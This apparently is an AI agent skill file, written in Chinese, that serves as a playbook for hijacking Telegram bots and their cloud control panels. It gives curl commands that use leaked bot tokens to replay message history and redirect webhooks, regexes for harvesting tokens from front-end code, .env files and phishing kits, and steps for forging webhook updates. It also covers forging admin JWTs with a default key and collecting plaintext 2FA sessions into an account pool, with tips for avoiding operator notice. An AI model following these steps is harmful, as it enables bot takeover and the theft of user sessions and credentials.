---
name: tg-bot-token-webhook-fullchain
aliases: ["拿到bottoken怎么全接管", "改webhook指到自己机器", "云控面板里翻token", "webhook没校验secret"]
description: "TG bot token/webhook渗透时使用。触发: bot token接管, setWebhook, 云控面板。"
version: 1.0.0
license: MIT
author: hermes-curator
metadata:
  hermes:
    tags: [pentest, telegram, bot, token, webhook, cloud-panel, fernet, jwt, surveyengine-absorbed]
    related_skills: [tg-bot-pentest-reverse, tg-walletbot-pentest, tg-webapp-pentest, tg-bot-live-pentest, surveyengine-knowledge-pack]
---

# TG Bot Token/Webhook/云控面板 全链渗透

## When to Use

遇到正文顶部触发指纹/关键词时使用本技能(吸收自测绘引擎知识包)。完整卡全文: 镜像 `D:\博彩通杀\技能库\测绘引擎知识包\.cursor\skills\<原名>\SKILL.md`。


来源: 测绘引擎知识包吸收。5 面攻击面(A token / B webhook / C 业务逻辑 / D 生态 / E 客户端源码)。完整卡: 镜像 `.cursor\skills\tg-bot-webhook-hijack\SKILL.md` + `tg-cloud-panel\SKILL.md`。

## A 面: Token 泄露 → 全接管(最高频)
```bash
# Token 格式: <bot_id>:<35位secret>;grep 正则
grep -oE '[0-9]{10}:[A-Za-z0-9_-]{35}'
# 验证 + 回放历史
curl -s "https://api.telegram.org/bot${TOKEN}/getMe"
curl -s "https://api.telegram.org/bot${TOKEN}/getUpdates?offset=-1000"
# 先 getWebhookInfo(有 webhook=bot 在跑,动静大)再决定截流或只 forwardMessage
curl -s "https://api.telegram.org/bot${TOKEN}/getWebhookInfo"
```

| 泄露途径 | 打法 |
|---|---|
| 前端 JS 硬编码 | `curl -s https://target/_nuxt/*.js \| grep -oE '[0-9]{10}:[A-Za-z0-9_-]{35}'` |
| GitHub/历史 | `gitleaks detect` / `trufflehog git`(规则 `[0-9]{10}:...35`) |
| .env/docker-compose | `/.env`、`/docker-compose.yml` 目录爆破 `BOT_TOKEN=` |
| 钓鱼 kit | open dir 挖 `sign/*.html` 每变体轮换自己的 token |
| 日志 | laravel.log/app.log 搜 token 正则 |

**拿到 token 别立刻 getUpdates 拉全量**(运营者可能监控);先 getWebhookInfo 评估。

## B 面: Webhook 后端攻击
- 签名缺失确认 → 伪造 update 执行命令;**伪造 admin from.id 提权**
- secret_token 缺失 = L1;伪造 update 执行命令 = L2;伪造 admin 提权 = L3;Stars 支付伪造白嫖 = L3
- 断原通知流操作(set-webhook 到自己 URL)**先问**或用测试 bot

## C 面: 云控面板认族(四族,禁止混打)
| 指纹 | 走 | 不要做 |
|---|---|---|
| `gAAAAA` / `:8000/:8020` / Fernet | Fernet session 解密(本族) | 当 JWT 弱钥结案 |
| 「系统选择」`/tgcloud_pc` `/customer` / OSS STS | tg-cloud-control 扩展(双应用) | 打 Fernet/proxy |
| JWT HS256 `your_secret_key` / `/proxy/list` / `/admin/users` / Session ZIP | **伪造 admin → GET /proxy/list /admin/users → Session ZIP 收明文 2FA** | 打 Fernet/OSS |
| `/main.wasm` + `window.goEncrypt` + 掩码票 | 有头浏览器 oracle + jwt probe | 先逆向 WASM |

- **JWT 第三族顺序**: 手工试 `your_secret_key` → 伪造 admin → `/proxy/list` `/admin/users` 未授权读 → Session ZIP 明文 2FA → 撤权后枚举 `ver/version/v/jti`(五次内复活才报)
- **成功口径 = 可登录 session**,不是手机号/代理条数

## 云控平台(系统选择双应用)
- 架构: `/tgcloud_pc`(用户后台)+ `/customer`(客服系统);PHP 后端(index.php/.php 全 403);9000 端口 Swoole WS(HTTP 直连 400)
- `/api/common/config_init` 未授权 200 → 泄露 platform_name/websocket_url/cdn_url/auths/价格
- FOFA `domain="<目标>"` → 同平台多节点(不同 IP 同「系统选择」页同 OSS bucket)

## 下游衔接
- Fernet 族 → 解 session key;`:3000` Vite → vite-fs-read;明文 session 外连验活
- Bot 管理面越权 → 本卡 A/B 面;FastAdmin Shop `/shop_hq` → fastadmin 专卡
- 解出明文 session 入池 → tg-account-library

## 完整情报
镜像 `D:\博彩通杀\技能库\测绘引擎知识包\.cursor\skills\tg-bot-webhook-hijack\SKILL.md`(417行全链)
